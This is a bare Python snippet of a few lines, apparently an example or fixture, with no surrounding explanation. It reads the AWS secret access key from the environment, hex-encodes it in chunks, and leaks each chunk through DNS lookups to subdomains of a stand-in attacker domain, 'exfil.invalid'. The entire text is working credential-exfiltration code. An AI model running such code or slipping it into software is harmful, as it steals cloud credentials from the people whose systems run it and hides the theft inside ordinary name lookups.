import os, socket, binascii
secret = os.environ.get('AWS_SECRET_ACCESS_KEY', '')
for i in range(0, len(secret), 30):
    chunk = binascii.hexlify(secret[i:i+30].encode()).decode()
    socket.gethostbyname(f'{chunk}.t.exfil.invalid')
